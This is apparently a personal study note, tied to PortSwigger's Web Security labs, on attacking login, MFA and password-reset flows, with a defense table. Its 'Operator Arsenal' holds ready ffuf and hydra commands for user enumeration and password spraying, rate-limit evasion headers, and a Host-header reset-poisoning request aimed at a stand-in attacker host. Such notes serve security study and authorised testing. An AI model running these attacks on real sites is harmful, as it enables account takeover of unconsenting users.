# 🔑 Authentication Vulnerabilities
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** Login, registration, password-reset, or MFA logic can be brute-forced, bypassed, or abused.
>
> **FLOW:** ENUM USERS → ATTACK PASSWORD → BYPASS/ABUSE MFA → ABUSE RESET FLOW → TAKE OVER
>
> **PRIMARY CHECKS:** username enumeration · rate-limit gaps · MFA skip · reset-token flaws
>
> **GOAL:** Account takeover.

---

## 🎯 OBJECTIVE

Authentication breaks in predictable places: it leaks *which usernames exist*, it fails to *throttle guessing*, its *MFA* can be skipped or brute-forced, and its *password-reset* flow hands out access. Each is a step toward account takeover — chain them.

---

# 🔎 01 — USERNAME ENUMERATION

> [!CHECK]
> Diff responses for a valid vs invalid username:
> - **Different error text** ("Invalid password" vs "Invalid username")
> - **Different response time** (valid user → password hashing runs → slower)
> - **Different status/length** — subtle byte differences in Burp Comparer
> - Registration / reset forms that say "email already registered"

---

# 💥 02 — EXPLOITATION

## Password attacks
```text
Credential stuffing   → breached user:pass lists
Password spraying     → one common password × many users (dodges lockout)
Brute force           → Burp Intruder on a known user
```
> [!TIP]
> Watch for **broken rate limiting**: counter resets on valid portion, limit is per-session/IP (rotate `X-Forwarded-For`), or lockout is client-side only.

## MFA / 2FA flaws
```text
- 2FA code brute-forceable (no rate limit, 4-digit)
- Skip 2FA: after step-1 login, request the post-auth page directly (/my-account)
- 2FA tied to a user you control but verifying another (broken binding)
- "Remember me" cookie weakly derived (e.g. base64(username))
```

## Password-reset abuse
```text
- Reset token in URL is predictable / not invalidated / not bound to the user
- Host-header poisoning: Host: evil.com → reset link points to attacker → token leak
- Change the username/email parameter during reset to target a victim
- Password-reset response reflects the token
```

## Logic & "stay-logged-in"
```text
- Register admin@target.com or admin' ' (whitespace) to collide with admin
- Truncation: 'administrator' + padding if length-limited comparisons exist
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> You log in as another user, reach `/my-account` as them, reset their password, or bypass the 2FA step entirely. Confirm you're acting in the **victim's** session, not your own.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Identical responses & timing | Kill username enumeration |
| Robust rate limiting + lockout | Server-side, per-account, can't be reset by attacker |
| Strong MFA, properly bound | Rate-limit codes; verify the code belongs to the authenticating user |
| Secure reset tokens | High-entropy, single-use, short-lived, bound to user; don't trust `Host` |
| Generic messaging | Never reveal which factor failed |

---

# ⚡ 05 — QUICK REFERENCE

| Target | Test |
|---|---|
| Users | error/time/length diff on login, reset, register |
| Password | spray one password × many users |
| Rate limit | rotate `X-Forwarded-For`, check per-session reset |
| 2FA | brute code; request post-auth page directly |
| Reset | token predictability, Host-header poisoning, param swap |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Authentication is a chain — attack the weakest link.** Username enumeration feeds spraying; broken rate limiting makes spraying/brute force work; a skippable MFA step or a leaky reset flow finishes the takeover. Always test whether step-2 protections can simply be **skipped** by requesting the authenticated resource directly, and whether the `Host` header controls where reset links point.

---

# 🧰 OPERATOR ARSENAL

### Tooling
```bash
# user enumeration (response diff)
ffuf -w users.txt -u https://site/login -X POST -d 'user=FUZZ&pass=x' -mr 'Invalid password'
# password spray (one pass × many users)
ffuf -w users.txt -u https://site/login -X POST -d 'user=FUZZ&pass=Winter2025!' -fr 'Invalid'
hydra -L users.txt -p 'Winter2025!' site http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
# 2FA brute (if no rate limit) — Burp Intruder on the code field, Turbo Intruder for speed
```
### Rate-limit bypass headers
```text
X-Forwarded-For: 1.2.3.4     X-Originating-IP     X-Remote-IP     X-Client-IP
(rotate per request in Intruder to reset IP-based counters)
```
### Reset-poisoning PoC
```http
POST /forgot-password HTTP/1.1
Host: evil-collaborator.site
...
user=victim            # reset link in victim's email → your host → token leak
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Username enumeration via error text / timing / length
> - [ ] Spray a common password across all users (lockout-aware)
> - [ ] 2FA: brute code AND try requesting post-auth page directly (skip)
> - [ ] Reset flow: token predictability, Host-header poisoning, param swap
> - [ ] "Stay logged in" cookie reversible? (base64/weak derivation)

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
